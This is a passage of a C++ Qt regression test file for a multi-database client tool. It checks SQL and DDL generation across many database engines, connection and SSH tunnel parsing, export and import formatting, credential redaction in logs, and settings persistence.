        QVERIFY(quesail::mysqlAccountExistsInCatalog({{QStringLiteral("root"), QStringLiteral("localhost")}}, QStringLiteral("root"), QStringLiteral("LOCALHOST")));
        QCOMPARE(quesail::buildMariaDbFallbackCurrentDatabaseSql(QStringLiteral("app_db")),
                 QStringLiteral("SELECT 'app_db' AS database_name;"));

        QVERIFY(quesail::resolveMcpPermissionForConnection(
                    {{QStringLiteral("p1"), quesail::McpConnectionPermissionLevel::ReadWriteWithApproval}},
                    QStringLiteral("p1")) == quesail::McpConnectionPermissionLevel::ReadWriteWithApproval);
        QCOMPARE(quesail::requiredPrivateKeyFilePosixMode(), 0600);
        QVERIFY(!quesail::shouldMaskPasswordFieldInput(true));
        QCOMPARE(quesail::normalizeWindowsUncProfilePath(QStringLiteral("\\\\fileserver\\profiles\\user\\p.json")),
                 QStringLiteral("\\\\fileserver\\profiles\\user\\p.json"));
    }

    // BQ4 & BQ5 & BQ6: PG routines & Yugabyte MVs, Oracle overload dedup & scheduler run log, tablespaces, DDL fixes
    {
        const QString callSql = quesail::buildPostgresProcedureCallPreviewSql(
            QStringLiteral("public"), QStringLiteral("sync_order"),
            {{QStringLiteral("p_id"), QStringLiteral("IN"), QStringLiteral("int")},
             {QStringLiteral("p_state"), QStringLiteral("INOUT"), QStringLiteral("text")},
             {QStringLiteral("p_err"), QStringLiteral("OUT"), QStringLiteral("text")}});
        QVERIFY(callSql.startsWith(QStringLiteral("CALL \"public\".\"sync_order\"(:p_id, NULL /* p_state INOUT text */);")));
        QVERIFY(quesail::buildPostgresRoutinesCatalogSql(QStringLiteral("public"), true, true).contains(QStringLiteral("'p'")));
        QVERIFY(quesail::buildYugabyteMaterializedViewsCatalogSql(QStringLiteral("public")).contains(QStringLiteral("pg_matviews")));

        QCOMPARE(quesail::deduplicateOraclePackageOverloadMembers({
                     {QStringLiteral("CALC"), QStringLiteral("1"), QStringLiteral("1")},
                     {QStringLiteral("CALC"), QStringLiteral("1"), QStringLiteral("1")},
                     {QStringLiteral("CALC"), QStringLiteral("2"), QStringLiteral("2")}}),
                 QStringList({QStringLiteral("CALC#1"), QStringLiteral("CALC#2")}));

        QVERIFY(quesail::buildOracleCreateTablespaceDdl(QStringLiteral("TS_DATA"), QStringLiteral("/u01/ts_data.dbf"), QStringLiteral("500M"), true)
                    .contains(QStringLiteral("AUTOEXTEND ON")));
        QCOMPARE(quesail::buildPostgresCreateTablespaceDdl(QStringLiteral("fast_ssd"), QStringLiteral("/mnt/ssd/pg"), QStringLiteral("dba")),
                 QStringLiteral("CREATE TABLESPACE \"fast_ssd\" OWNER \"dba\" LOCATION '/mnt/ssd/pg';"));
        QVERIFY(quesail::buildOracleSchedulerRunLogSql(QStringLiteral("APP"), QStringLiteral("NIGHTLY"), true)
                    .contains(QStringLiteral("ALL_SCHEDULER_JOB_RUN_DETAILS")));

        QVERIFY(quesail::buildMariaDbCheckConstraintsCatalogSql(QStringLiteral("shop"), QStringLiteral("items"))
                    .contains(QStringLiteral("CHECK_CONSTRAINTS")));
        QCOMPARE(quesail::formatMysqlFunctionalIndexExpression(QStringLiteral("LOWER(email)")),
                 QStringLiteral("(LOWER(email))"));
        QVERIFY(quesail::supportsPostgresGeneratedColumnsForEngine(quesail::DatabaseKind::TimescaleDb, 15));
        QCOMPARE(quesail::normalizeDamengNvarcharColumnTypeDdl(QStringLiteral("NVARCHAR2"), 128),
                 QStringLiteral("NVARCHAR2(128)"));
        const QString strippedPk = quesail::deduplicateSqliteTablePrimaryKeyDdl(
            QStringLiteral("CREATE TABLE \"t\" (\"id\" INTEGER PRIMARY KEY AUTOINCREMENT, \"name\" TEXT, PRIMARY KEY (\"id\"));"));
        QCOMPARE(strippedPk.count(QStringLiteral("PRIMARY KEY"), Qt::CaseInsensitive), 1);
    }

    // BQ7 & BQ8 & BQ9: ClickHouse settings/AggFunc, script quoting/ordering/CSV CRLF, Oracle TZ literal, MSSQL count, PG text[], MySQL sha2
    {
        QCOMPARE(quesail::appendClickHouseTableSettingsClause(
                     QStringLiteral("CREATE TABLE t (id Int32) ENGINE = MergeTree ORDER BY id;"),
                     {{QStringLiteral("index_granularity"), QStringLiteral("8192")}}),
                 QStringLiteral("CREATE TABLE t (id Int32) ENGINE = MergeTree ORDER BY id SETTINGS index_granularity = 8192;"));
        QVERIFY(quesail::isClickHouseAggregateFunctionType(QStringLiteral("AggregateFunction(uniq, String)")));

        QCOMPARE(quesail::quotePostgresColumnWithEmbeddedDoubleQuotes(QStringLiteral("col\"a")),
                 QStringLiteral("\"col\"\"a\""));
        QCOMPARE(quesail::escapeSnowflakeSqlStringLiteral(QStringLiteral("a\\b'c")),
                 QStringLiteral("'a\\\\b''c'"));
        QCOMPARE(quesail::formatSqlInsertValueOrNull(quesail::DatabaseKind::Db2, QVariant()),
                 QStringLiteral("NULL"));
        QCOMPARE(quesail::sanitizeCsvOutputLineEndings(QStringLiteral("a,b\n1,2\r3,4"), true),
                 QStringLiteral("a,b\r\n1,2\r\n3,4"));

        QCOMPARE(quesail::formatOracleTimestampWithTimeZoneLiteral(QStringLiteral("2026-12-14T16:00:00Z")),
                 QStringLiteral("TIMESTAMP '2026-12-14 16:00:00 +00:00'"));
        QCOMPARE(quesail::buildSafeTotalRowCountSql(quesail::DatabaseKind::SQLServer, QStringLiteral("SELECT id FROM orders ORDER BY id DESC;")),
                 QStringLiteral("SELECT COUNT_BIG(*) FROM (SELECT id FROM orders) AS _quesail_cnt;"));
        QVERIFY(quesail::canEditNotNullColumnWithNonEmptyInput(true, QStringLiteral("active")));
        QVERIFY(quesail::postgresColumnTypeNeedsTextCastForLeft(QStringLiteral("text[]")));
    }

    // BQ10–BQ17: Kafka/ZK/Neo4j, GPT-5 temp, monitor non-negative delta, keymap tooltip, tab save/badge, grid pairs/int, settings
    {
        QCOMPARE(quesail::normalizeKafkaBootstrapServers(QStringLiteral("PLAINTEXT://b1:9092, b2:9093")),
                 QStringList({QStringLiteral("b1:9092"), QStringLiteral("b2:9093")}));
        QVERIFY(quesail::kafkaVersionUsesLegacyZookeeperDiscovery(QStringLiteral("1.1.0")));
        QCOMPARE(quesail::rewriteZooKeeperConnectStringForTunnel(QStringLiteral("zk1:2181,zk2:2181/kafka"), QStringLiteral("127.0.0.1"), 22181),
                 QStringLiteral("127.0.0.1:22181/kafka"));

        const auto bolt3 = quesail::resolveNeo4jBoltCompatibility(QStringLiteral("3.5.34"));
        QCOMPARE(bolt3.majorProtocol, 3);
        QVERIFY(!bolt3.supportsMultiDatabase);

        QVERIFY(quesail::aiModelRejectsCustomTemperature(QStringLiteral("gpt-5")));
        QVERIFY(quesail::aiModelRejectsCustomTemperature(QStringLiteral("o3-mini")));
        QCOMPARE(quesail::computeSafeNonNegativeCounterDelta(500.0, 525.0), 25.0);

        quesail::KeymapProfile kp;
        kp.bindings.append({QStringLiteral("edit.redo"), QStringLiteral("Redo"), QStringLiteral("Edit"), QStringLiteral("Ctrl+Y")});
        QCOMPARE(quesail::formatActionTooltipWithActiveShortcut(QStringLiteral("Redo"), kp, QStringLiteral("edit.redo")),
                 QStringLiteral("Redo (Ctrl+Y)"));

        QCOMPARE(quesail::ui::resolveSavedQueryTargetPathWithoutDuplicate(QStringLiteral("/work/q1.sql"), QStringLiteral("/work/q1 copy.sql")),
                 QStringLiteral("/work/q1.sql"));
        const auto prodBadge = quesail::ui::buildStatusBarConnectionBadge(QStringLiteral("MainProd"), quesail::ConnectionEnvironment::Production, true);
        QVERIFY(prodBadge.showProductionWarningFrame);
        QVERIFY(!quesail::ui::clearConnectionDeleteActionLabel().isEmpty());

        const auto vert = quesail::ui::buildVerticalRecordViewPairs({QStringLiteral("id"), QStringLiteral("qty")}, {QStringLiteral("1"), QStringLiteral("1500")});
        QCOMPARE(vert.size(), 2);
        QCOMPARE(quesail::ui::formatUnformattedIntegerCellSafely(123456), QStringLiteral("123456"));
    }
}

void WorkbenchRegressionTest::testSprintBQBugFixesAndRegressions() {
    // Regression BQ1 & BQ2 & BQ3: Secret redaction in CLI logging; forced password error detection; duplicate MySQL account detected
    {
        const QString safeLog = quesail::redactCliConnectionArgForLogging(
            QStringLiteral("driver=mysql|host=db.internal|user=alice|password=\"sup3r|sec\"|database=app"));
        QVERIFY(!safeLog.contains(QStringLiteral("sup3r")));
        QVERIFY(safeLog.contains(QStringLiteral("password=******")));

        QVERIFY(quesail::buildPostgresSchemaEnsureAndOwnerDdl(QStringLiteral("analytics")).size() == 1);
        QVERIFY(!quesail::diagnoseMysqlCachingSha2PasswordError(QStringLiteral("Plugin caching_sha2_password requires Public Key Retrieval")).isEmpty());
    }

    // Regression BQ6 & BQ8 & BQ9 & BQ10: ClickHouse SETTINGS deduplication; PG DDL dependency order; MSSQL top-level ORDER BY strip; Kafka timestamp sort & TLS pairing
    {
        QCOMPARE(quesail::orderPostgresSchemaDdlObjects(
                     {QStringLiteral("S")}, {QStringLiteral("T_ENUM")}, {QStringLiteral("SEQ")},
                     {QStringLiteral("TBL")}, {QStringLiteral("IDX")}, {QStringLiteral("VW")}, {QStringLiteral("TRG")}),
                 QStringList({QStringLiteral("S"), QStringLiteral("T_ENUM"), QStringLiteral("SEQ"),
                              QStringLiteral("TBL"), QStringLiteral("IDX"), QStringLiteral("VW"), QStringLiteral("TRG")}));

        QString err;
        QVERIFY(quesail::buildKafkaSslClientProperties(
                    {QStringLiteral("/ca.pem"), QStringLiteral("/client.pem"), QString()}, &err).isEmpty());
        QVERIFY(!err.isEmpty());

        const auto sortedKafka = quesail::sortKafkaMessagesByTimestamp({
            {0, 1, 1000, QStringLiteral("k1"), QStringLiteral("old")},
            {0, 2, 3000, QStringLiteral("k2"), QStringLiteral("newest")},
            {1, 1, 2000, QStringLiteral("k3"), QStringLiteral("mid")}}, true);
        QCOMPARE(sortedKafka.first().key, QStringLiteral("k2"));
    }

    // Regression BQ12–BQ17: Dashboard negative delta clamped to 0; AltGr shortcut detected; Settings persistence round-trip
    {
        QCOMPARE(quesail::computeSafeNonNegativeCounterDelta(9000.0, 12.0), 0.0);
        QVERIFY(!quesail::aiModelRejectsCustomTemperature(QStringLiteral("gpt-4o")));
        QVERIFY(quesail::isAltGrPrintableConflictSequence(QStringLiteral("Ctrl+Alt+8")));

        ApplicationSettings s;
        s.closeAllTabsOnDisconnect = true;
        s.deferPasswordPromptUntilStartupComplete = false;
        s.lockProtectedConnectionEdits = true;

        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings restored;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, restored, &err));
        QVERIFY(restored.closeAllTabsOnDisconnect);
        QVERIFY(!restored.deferPasswordPromptUntilStartupComplete);
        QVERIFY(restored.lockProtectedConnectionEdits);
    }
}

void WorkbenchRegressionTest::testSprintBRFeatures() {
    // Group 1: Redshift catalog
    QVERIFY(quesail::buildRedshiftSetDefaultSchemaSql("analytics").contains("SET search_path TO \"analytics\", \"$user\", public"));
    QVERIFY(quesail::buildRedshiftExternalTablesTreeSql("ext_s").contains("svv_external_tables"));
    QVERIFY(quesail::buildRedshiftMaterializedViewsSql("public").contains("c.relkind = 'm'"));
    QCOMPARE(quesail::formatRedshiftExtendedColumnType("com.amazon.redshift.util.RedshiftObject"), QStringLiteral("SUPER"));

    // Group 2: Snowflake, BigQuery & Databricks
    QVERIFY(quesail::buildSnowflakeDynamicTablesSql("PROD_DB", "ANALYTICS").contains("SHOW DYNAMIC TABLES IN SCHEMA \"PROD_DB\".\"ANALYTICS\""));
    QVERIFY(quesail::buildSnowflakeDynamicTableDdlSql("PROD_DB", "ANALYTICS", "DT_ORDERS").contains("GET_DDL('DYNAMIC TABLE'"));
    {
        quesail::BigQuerySessionConfig cfg;
        cfg.createSession = true;
        QVERIFY(quesail::buildBigQuerySessionJobProperties(cfg).value("createSession").toBool());
        cfg.createSession = false;
        cfg.sessionId = QStringLiteral("sess-123");
        const auto props = quesail::buildBigQuerySessionJobProperties(cfg).value("connectionProperties").toArray();
        QCOMPARE(props.size(), 1);
        QCOMPARE(props.at(0).toObject().value("value").toString(), QStringLiteral("sess-123"));
    }
    QCOMPARE(quesail::buildAzureDatabricksSchemasSql("main_cat"), QStringLiteral("SHOW SCHEMAS IN `main_cat`;"));

    // Group 3: DB2 & SAP HANA
    {
        const auto props = quesail::buildDb2ApplicationNameProperties(QStringLiteral("Quesail;Studio"));
        QCOMPARE(props.size(), 2);
        QCOMPARE(props.at(0).second, QStringLiteral("QuesailStudio"));
        QVERIFY(quesail::isHanaVectorColumnType(QStringLiteral("REAL_VECTOR(1536)")));
        QCOMPARE(quesail::formatHanaVectorTypeDdl(QStringLiteral("REAL_VECTOR"), 1536), QStringLiteral("REAL_VECTOR(1536)"));
    }

    // Group 4: Hive / Spark / Transwarp & Analytical JDBC
    QCOMPARE(quesail::formatHiveBinaryEditLiteral(QByteArray("\xAB\xCD", 2), true), QStringLiteral("unhex('ABCD')"));
    QCOMPARE(quesail::buildHiveAndInceptorRoutineCatalogSqls("dw", true).size(), 2);
    QCOMPARE(quesail::buildSparkSql3CatalogTablesSql("iceberg", "sales"), QStringLiteral("SHOW TABLES IN `iceberg`.`sales`;"));
    QVERIFY(quesail::applyTeradataPreviewRowLimitSql("SELECT DISTINCT col1 FROM big_tbl", 500).contains("TOP 500"));

    // Group 5: DynamoDB & Cloudflare D1
    {
        const auto req = quesail::buildDynamoListTablesRequest(QStringLiteral("tbl_a"), 50);
        QCOMPARE(req.action, QByteArrayLiteral("ListTables"));
        QCOMPARE(req.body.value("ExclusiveStartTableName").toString(), QStringLiteral("tbl_a"));
    }

    // Group 6: Third-Party Connection Import & Archive
    {
        const QByteArray ideaXml = R"xml(
            <project><component name="DataSourceManagerImpl">
              <data-source name="SF Prod">
                <jdbc-driver>net.snowflake.client.jdbc.SnowflakeDriver</jdbc-driver>
                <jdbc-url>jdbc:snowflake://acct.snowflakecomputing.com:443/?db=ANALYTICS</jdbc-url>
                <user-name>analyst</user-name>
              </data-source>
            </component></project>
        )xml";
        const auto imported = quesail::parseIdeaNonStandardDataSourcesXml(ideaXml);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.at(0).profile.driver, quesail::DatabaseKind::Snowflake);
        QCOMPARE(imported.at(0).profile.database, QStringLiteral("ANALYTICS"));
        QVERIFY(imported.at(0).profile.password.isEmpty());
        QCOMPARE(quesail::resolveDbeaverImportedDatabaseKind("ibm_db2", "jdbc:db2://host:50000/SAMPLE"), quesail::DatabaseKind::Db2);
        QCOMPARE(quesail::remapImportedCrossPlatformPath("C:\\Users\\alice\\.ssh\\id_ed25519", "/home/alice", true),
                 QStringLiteral("/home/alice/.ssh/id_ed25519"));
        quesail::ConnectionProtectionExportMeta meta{true, true, QStringLiteral("production")};
        const auto restoredMeta = quesail::parseConnectionProtectionMeta(quesail::serializeConnectionProtectionMeta(meta));
        QVERIFY(restoredMeta.readOnly && restoredMeta.safeModeEnabled);
        QCOMPARE(restoredMeta.environmentTag, QStringLiteral("production"));
    }

    // Group 7: SSH Tunnel, Proxy & SSL/Reconnect
    {
        const auto agentRes = quesail::resolveSshAgentSocketResolution("/tmp/bitwarden-agent.sock", "/tmp/default.sock");
        QVERIFY(agentRes.valid && agentRes.isCustomOverride);
        const auto hops = quesail::parseSshProxyJumpChain("ops@bastion1.example:2222,[::1]:2200");
        QCOMPARE(hops.size(), 2);
        QCOMPARE(hops.at(0).port, 2222);
        QCOMPARE(hops.at(1).host, QStringLiteral("::1"));
        QVERIFY(quesail::supportsSocksProxyForDatabase(quesail::DatabaseKind::Oracle));
        QVERIFY(quesail::supportsSocksProxyForDatabase(quesail::DatabaseKind::Redshift));
        QCOMPARE(quesail::formatSocks5ProxyEndpoint("127.0.0.1", 1080), QStringLiteral("socks5://127.0.0.1:1080"));
        const auto rec = quesail::evaluateSqlServerAutoReconnect("TCP Provider: Communication link failure", 0, 3);
        QVERIFY(rec.shouldReconnect && rec.delayMs >= 500);
    }

    // Group 8: Table Design & SQL Server / PG / ClickHouse DDL
    {
        QVERIFY(quesail::buildMariaDbSystemVersioningClause(true).contains("WITH SYSTEM VERSIONING"));
        QVERIFY(quesail::buildMariaDbSystemTimeAsOfQuery("`orders`", "2026-01-01 00:00:00").contains("FOR SYSTEM_TIME AS OF"));
        QVERIFY(quesail::appendMariaDbCompressedColumnAttribute("`payload` TEXT", true).contains("COMPRESSED"));
        QVERIFY(quesail::buildSqlServerComputedColumnDdl("total", "qty * price", true, true).contains("PERSISTED NOT NULL"));
        QVERIFY(quesail::buildSqlServerExtendedPropertyDdl("dbo", "orders", "status", "Order state").contains("sp_addextendedproperty"));
        quesail::SqlServerIndexDdlSpec ix;
        ix.schema = QStringLiteral("dbo");
        ix.tableName = QStringLiteral("orders");
        ix.indexName = QStringLiteral("ix_orders_cust");
        ix.keyColumns << QStringLiteral("customer_id");
        ix.includeColumns << QStringLiteral("total");
        ix.unique = true;
        const QString ixDdl = quesail::buildSqlServerIndexSourceDdl(ix);
        QVERIFY(ixDdl.contains("CREATE UNIQUE NONCLUSTERED INDEX [ix_orders_cust]") && ixDdl.contains("INCLUDE ([total])"));
        QVERIFY(quesail::buildPostgresTableConstraintsCatalogSql("public", "orders").contains("pg_get_constraintdef"));
    }

    // Group 9: DuckDB & Oracle Introspection
    QVERIFY(quesail::buildDuckDbAllSchemasCatalogSql(false).contains("NOT IN ('information_schema', 'pg_catalog')"));
    QCOMPARE(quesail::buildDuckDbGeometryWktAliasedProjectionExpr("geom", "GEOMETRY"), QStringLiteral("ST_AsText(\"geom\") AS \"geom\""));
    QVERIFY(quesail::buildDuckDbImportParquetSql("events", "/tmp/events.parquet", true).contains("read_parquet"));
    QVERIFY(quesail::isOracleSystemSchemaName("MDSYS"));
    QVERIFY(!quesail::buildOracleSchemasCatalogSql(false).isEmpty());
    QStringList wideOracleCols;
    wideOracleCols.reserve(260);
    for (int i = 0; i < 260; ++i)
        wideOracleCols.append(QStringLiteral("C"));
    QCOMPARE(quesail::splitOracleWideTableColumnsForSafeFetch(wideOracleCols, 128).size(), 3);

    // Group 10: Export, Import & Backup Tools
    {
        QVERIFY(quesail::buildPostgresDatabaseExportHeaderSql("app_db", true).contains("CREATE DATABASE \"app_db\""));
        QCOMPARE(quesail::wrapExportDefaultFunctionExpression(quesail::DatabaseKind::MySQL, "CURRENT_TIMESTAMP()"),
                 QStringLiteral("(CURRENT_TIMESTAMP())"));
        QCOMPARE(quesail::normalizeExportCodePageName("WIN1250"), QStringLiteral("Windows-1250"));
        QVector<quesail::DatabaseOverviewRow> ov{{"app", 12, 4096, "utf8mb4"}};
        QVERIFY(quesail::exportDatabaseOverviewReport("prod", ov, "markdown").contains("| app | 12 |"));
        quesail::SavedExportPreset preset{"daily", "sql", "/tmp/out", "win1250", true, true, true};
        const auto parsedPreset = quesail::parseSavedExportPreset(quesail::serializeSavedExportPreset(preset));
        QCOMPARE(parsedPreset.encoding, QStringLiteral("Windows-1250"));
        QVERIFY(parsedPreset.singleFilePerDatabase);
        QVERIFY(quesail::buildConsolidatedDatabaseSqlExport("app", {"CREATE TABLE t(id INT)"}, {"INSERT INTO t VALUES (1)"}).contains("BEGIN;"));
        QVERIFY(quesail::formatQueryResultForClipboard({"id", "name"}, {{"1", "Alice"}}, "markdown").contains("| Alice |"));
        QCOMPARE(quesail::parsePgToolMajorVersion("pg_dump (PostgreSQL) 18.1"), 18);
        QVERIFY(quesail::isPgDumpVersionCompatible(18, 18));
        QCOMPARE(quesail::resolveRestoreTargetDatabase("", "", {"template0", "app_main"}), QStringLiteral("app_main"));
        QCOMPARE(quesail::filterExportScopeDatabases({"db1", "db2"}, "db2", false), QStringList{QStringLiteral("db2")});
        QVERIFY(quesail::buildImportUpsertSql(quesail::DatabaseKind::PostgreSQL, "items", {"id", "qty"}, {"id"}, {"1", "5"})
                    .contains("ON CONFLICT (\"id\") DO UPDATE SET"));
        QCOMPARE(quesail::formatSqlServerUnicodeImportLiteral("中文", true), QStringLiteral("N'中文'"));
        QVERIFY(quesail::planStreamingJsonImport(177394857).requiresStreaming);
    }

    // Group 11: Filter, SQL Helpers, Metadata Cache & Navigator
    {
        quesail::NamedFilterPreset nf{"active", "public.users", "active = true", "id DESC"};
        QCOMPARE(quesail::parseNamedFilterPreset(quesail::serializeNamedFilterPreset(nf)).whereClause, QStringLiteral("active = true"));
        QCOMPARE(quesail::suggestFirstLetterTableAlias("order_items", {"oi"}), QStringLiteral("oi2"));
        quesail::MetadataSnapshot snap;
        quesail::MetadataObject tbl;
        tbl.schema = QStringLiteral("public");
        tbl.name = QStringLiteral("new_tbl");
        tbl.kind = QStringLiteral("table");
        QVERIFY(quesail::upsertMetadataObjectIncrementally(snap, tbl));
        QCOMPARE(snap.objects.size(), 1);
        QVERIFY(quesail::removeMetadataObjectIncrementally(snap, "public", "new_tbl", "table"));
        QCOMPARE(snap.objects.size(), 0);
        QCOMPARE(quesail::formatNavigatorIdentifierLabel("MixedCase", quesail::DatabaseKind::PostgreSQL, true),
                 QStringLiteral("\"MixedCase\""));
        QCOMPARE(quesail::sortSchemasDeterministically({"zeta", "Alpha", "public"}, "public", true).first(),
                 QStringLiteral("public"));
        auto groups = quesail::assignTableToVirtualGroup({}, "Billing", "invoices");
        groups = quesail::assignTableToVirtualGroup(groups, "Billing", "INVOICES");
        QCOMPARE(groups.at(0).tableNames.size(), 1);
        QCOMPARE(quesail::sliceNavigatorDatabaseWindow({"d1", "d2", "d3"}, "", 1, 2).visibleItems.size(), 2);
    }

    // Group 12: Desktop Grid, Workspace Tabs & Settings
    {
        const auto fields = quesail::ui::buildSortedVerticalRecordFormFields(
            {"zebra", "alpha", "beta"}, {"3", "1", "2"}, true, "");
        QCOMPARE(fields.at(0).fieldName, QStringLiteral("alpha"));
        quesail::ui::WorkspaceSplitLayoutState split;
        split.primaryTabIds << QStringLiteral("tab1") << QStringLiteral("tab2");
        split = quesail::ui::moveTabToSplitPane(split, "tab2", 1, quesail::ui::WorkspaceSplitOrientation::Vertical);
        QCOMPARE(split.orientation, quesail::ui::WorkspaceSplitOrientation::Vertical);
        QCOMPARE(split.secondaryTabIds, QStringList{QStringLiteral("tab2")});
        quesail::ui::DetachedWindowContext ctx{"c1", "db_a", "public", "ord"};
        QCOMPARE(quesail::ui::syncDetachedWindowContext(ctx, "db_b", "sales").activeDatabase, QStringLiteral("db_b"));
        QCOMPARE(quesail::ui::preserveOpenEditorTabsAcrossReconnect({"t1", "t2", "t1"}, "c1", true).size(), 2);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath("settings.json");
        ApplicationSettings app;
        app.navigatorRowHeightPx = 30;
        app.navigatorFontSizePt = 15;
        app.defaultTablePropertiesTab = QStringLiteral("indexes");
        app.hideFilterDropHint = true;
        saveApplicationSettings(settingsPath, app);
        const auto reloaded = loadApplicationSettings(settingsPath);
        QCOMPARE(reloaded.navigatorRowHeightPx, 30);
        QCOMPARE(reloaded.navigatorFontSizePt, 15);
        QCOMPARE(reloaded.defaultTablePropertiesTab, QStringLiteral("indexes"));
        QVERIFY(reloaded.hideFilterDropHint);
        const QVector<PreferenceSearchEntry> entries{{"k1", "Grid", "Row Height", {"navigator", "density"}}};
        QCOMPARE(filterPreferenceEntries(entries, "density").size(), 1);
    }
}

void WorkbenchRegressionTest::testSprintBRBugFixesAndRegressions() {
    // Redshift DROP MATERIALIZED VIEW & isolated schemas
    QVERIFY(quesail::buildRedshiftDropMaterializedViewSql("analytics", "mv_sales", true, true)
                .startsWith("DROP MATERIALIZED VIEW IF EXISTS"));
    QVERIFY(quesail::buildRedshiftDatabaseIsolatedSchemasSql("warehouse_b").contains("database_name = 'warehouse_b'"));

    // Snowflake PAT never persists secret & externalbrowser forces OS browser
    const auto pat = quesail::buildSnowflakeCreatePatSql("alice", "ci_tok", 14, "ANALYST");
    QVERIFY(pat.mustNeverPersistSecret);
    QVERIFY(pat.sql.contains("PROGRAMMATIC ACCESS TOKEN"));
    QVERIFY(quesail::snowflakeAuthenticatorRequiresSystemBrowser("ExternalBrowser"));

    // Exasol views UNION ORDER BY stays outside derived subquery
    const QString exaSql = quesail::buildExasolViewsCatalogSql("APP", true);
    QVERIFY(exaSql.contains("UNION ALL") && exaSql.endsWith("ORDER BY v.VIEW_NAME;"));

    // DynamoDB ListTables pagination preserves LastEvaluatedTableName
    QJsonObject dynResp;
    dynResp.insert("TableNames", QJsonArray{QStringLiteral("t1")});
    dynResp.insert("LastEvaluatedTableName", QStringLiteral("t1"));
    const auto page = quesail::parseDynamoListTablesResponse(dynResp);
    QVERIFY(page.hasMore && page.lastEvaluatedTableName == QStringLiteral("t1"));

    // Cloudflare D1 preserves declared SELECT column order instead of QJsonObject alphabetical order
    QJsonObject d1Row;
    d1Row.insert("alpha", 1);
    d1Row.insert("zeta", 2);
    QCOMPARE(quesail::resolveCloudflareD1ColumnOrder(d1Row, {"zeta", "alpha"}),
             QStringList({QStringLiteral("zeta"), QStringLiteral("alpha")}));

    // SSH explicit port overrides ~/.ssh/config port
    QCOMPARE(quesail::resolveEffectiveSshPort(2222, 2200, 22), 2222);

    // PostgreSQL default sslmode must be 'prefer' (never 'disable') when unspecified
    QCOMPARE(quesail::resolvePostgresDefaultSslMode(quesail::DatabaseKind::PostgreSQL, ""), QStringLiteral("prefer"));

    // MySQL should NOT force group_concat_max_len unless explicitly configured
    QVERIFY(!quesail::shouldOverrideMysqlGroupConcatMaxLen(0));

    // MySQL CREATE TABLE strips inline PK when table-level PK exists (no Multiple primary key defined)
    const QString fixedMysqlDdl = quesail::preventDuplicateMysqlPrimaryKeyDdl(
        "CREATE TABLE `t` (`id` BIGINT NOT NULL PRIMARY KEY, `v` INT, PRIMARY KEY (`id`));");
    QCOMPARE(fixedMysqlDdl.count("PRIMARY KEY", Qt::CaseInsensitive), 1);

    // ClickHouse LowCardinality(Nullable(...)), Map formatting & Nullable filter operators
    QCOMPARE(quesail::wrapClickHouseLowCardinalityType("Nullable(String)", true),
             QStringLiteral("LowCardinality(Nullable(String))"));
    QVERIFY(quesail::clickHouseLowCardinalityNeedsSuspiciousSetting("Int64"));
    QCOMPARE(quesail::formatClickHouseMapValueDisplay({{"k", "v"}}), QStringLiteral("{'k': 'v'}"));
    QCOMPARE(quesail::extractClickHouseArrayElementType("Nullable(Array(Int32))"), QStringLiteral("Int32"));
    QVERIFY(quesail::clickHouseColumnSupportsValueFilterOperators("LowCardinality(Nullable(String))"));

    // Data Edit: JSON default '{}' + PostgreSQL ::jsonb cast + SQLite null BLOB length 0 + ClickHouse timestamp
    QCOMPARE(quesail::defaultInsertLiteralForColumnType(quesail::DatabaseKind::PostgreSQL, "jsonb", false),
             QStringLiteral("{}"));
    QCOMPARE(quesail::formatJsonbCellUpdateLiteral(quesail::DatabaseKind::PostgreSQL, "{\"a\":1}"),
             QStringLiteral("'{\"a\":1}'::jsonb"));
    QCOMPARE(quesail::safeBlobByteLength(QVariant()), 0);
    QCOMPARE(quesail::normalizeClickHouseTimestampInputForWrite("2026/05/01T12:30:00Z"),
             QStringLiteral("2026-05-01 12:30:00"));

    // Export / Import fixes: UnknownTable avoided, Html nbsp off by default, CSV breaks, multi-char delim, TSV all rows
    QCOMPARE(quesail::resolveSqlInsertExportTableName("UnknownTable", "SELECT * FROM sales.orders WHERE id > 1"),
             QStringLiteral("sales.orders"));
    QCOMPARE(quesail::formatHtmlExportCellText("", false), QString());
    QCOMPARE(quesail::formatCsvCellWithLineBreakPolicy("a\nb", quesail::CsvLineBreakPolicy::ReplaceWithSpace),
             QStringLiteral("a b"));
    QCOMPARE(quesail::splitDelimitedImportLine("a||\"b||c\"||d", "||"),
             QStringList({QStringLiteral("a"), QStringLiteral("b||c"), QStringLiteral("d")}));
    QCOMPARE(quesail::parseTsvImportRows("r1c1\tr1c2\nr2c1\tr2c2\nr3c1\tr3c2\n").size(), 3);

    // Filter ILIKE %, Duplicate alias guard, Desktop Ctrl+A scope & no auto-uppercasing default
    QCOMPARE(quesail::buildPostgresIlikeFilterPattern("acme"), QStringLiteral("%acme%"));
    QVERIFY(quesail::sqlTableReferenceAlreadyHasAlias("FROM customers c WHERE c.id = 1"));
    QVERIFY(!quesail::sqlTableReferenceAlreadyHasAlias("FROM customers WHERE id = 1"));
    QVERIFY(!quesail::ui::shouldShowFilterDropHint(true, false));
    QCOMPARE(quesail::ui::resolveScopedSelectAllTarget(true, true), quesail::ui::SelectAllScope::ActiveTextInput);
    QCOMPARE(quesail::ui::resolveScopedSelectAllTarget(false, true), quesail::ui::SelectAllScope::ResultGrid);
    ApplicationSettings defSettings;
    QVERIFY(!defSettings.autoUppercaseTableIdentifiers);
}

void WorkbenchRegressionTest::testSprintBSFeatures() {
    // Group 1: ER Diagrams & Charting
    {
        QCOMPARE(quesail::er::filterErDiagramSourceSchemas({"public", "sales", "pg_catalog", "information_schema"},
                                                         quesail::DatabaseKind::PostgreSQL, false),
                 QStringList({QStringLiteral("public"), QStringLiteral("sales")}));
        const QJsonArray hiddenArr = quesail::er::serializeHiddenErRelationships({QStringLiteral("fk_2"), QStringLiteral("fk_1")});
        QCOMPARE(quesail::er::parseHiddenErRelationships(hiddenArr).size(), 2);
        QVERIFY(quesail::er::resolveLiveErSchemaColorSlot("sales", "public", true, 6) >= 1);
        auto types = quesail::er::upsertErCustomDataType({}, {"public", "mood", "ENUM('happy','ok')"});
        types = quesail::er::upsertErCustomDataType(types, {"public", "mood", "ENUM('happy','sad')"});
        QCOMPARE(types.size(), 1);
        QVERIFY(quesail::computePieChartLabelLeftMarginPx({"VeryLongCategoryNameHere"}) >= 24);
        QCOMPARE(quesail::computeChartXAxisTickPositions(2, 50.0, 200.0),
                 QVector<double>({100.0, 200.0}));
    }

